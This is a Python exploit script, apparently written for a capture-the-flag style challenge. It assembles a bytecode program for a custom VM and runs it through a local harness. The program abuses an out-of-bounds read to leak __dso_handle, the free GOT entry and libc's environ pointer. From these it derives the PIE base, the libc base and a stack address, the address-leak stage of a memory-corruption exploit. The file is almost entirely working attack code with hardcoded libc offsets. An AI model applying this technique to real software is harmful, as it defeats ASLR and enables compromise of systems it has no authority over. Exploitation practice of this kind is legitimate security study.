import sys
sys.path.insert(0, "/tmp/ob")
from obasm import Program, DATA0, HEADER_BASE, STRIDE, SECRET_ADDR, DSO_HANDLE, FREE_GOT, offset_for_pie_addr, offset_for_abs_addr
from harness import Local

FREE_OFF_LIBC = 0xa52d0
ENVIRON_OFF_LIBC = 0x222200

p = Program()
p.ldimm(1, 0xFFFFFFFFFFFFFFFF)
p.obj(0, 1)                                  # object 0 = writer/reader, idx A=0

off_dso = offset_for_pie_addr(DSO_HANDLE, 0)
p.ldimm(2, off_dso)
p.rd(5, 0, 2)
p.out(5)                                      # leak dso_handle -> pie_base

off_free = offset_for_pie_addr(FREE_GOT, 0)
p.ldimm(2, off_free)
p.rd(6, 0, 2)
p.out(6)                                      # leak free@got -> libc_base

# now interactively receive an offset via IN to read environ (abs addr)
p.inp(2)                                      # reg2 = offset we compute and send
p.rd(7, 0, 2)
p.out(7)                                      # leak environ content -> stack addr

p.halt()

h = Local()
try:
    h.send_program(p.buf)
    banner = h.banner()
    print("banner:", banner)

    dso = h.out_u64()
    pie_base = dso - DSO_HANDLE
    print("pie_base:", hex(pie_base))

    free_leak = h.out_u64()
    libc_base = free_leak - FREE_OFF_LIBC
    print("libc_base:", hex(libc_base))

    environ_abs = libc_base + ENVIRON_OFF_LIBC
    off = offset_for_abs_addr(environ_abs, pie_base, 0)
    print("sending offset for environ:", hex(off))
    h.send_u64(off)

    stackptr = h.out_u64()
    print("environ content (stack addr, envp[0] location):", hex(stackptr))
finally:
    tail = h.drain(0.5)
    err = h.stderr_drain(0.3)
    if tail:
        print("tail stdout:", tail)
    if err:
        print("stderr:", err)
    h.close()
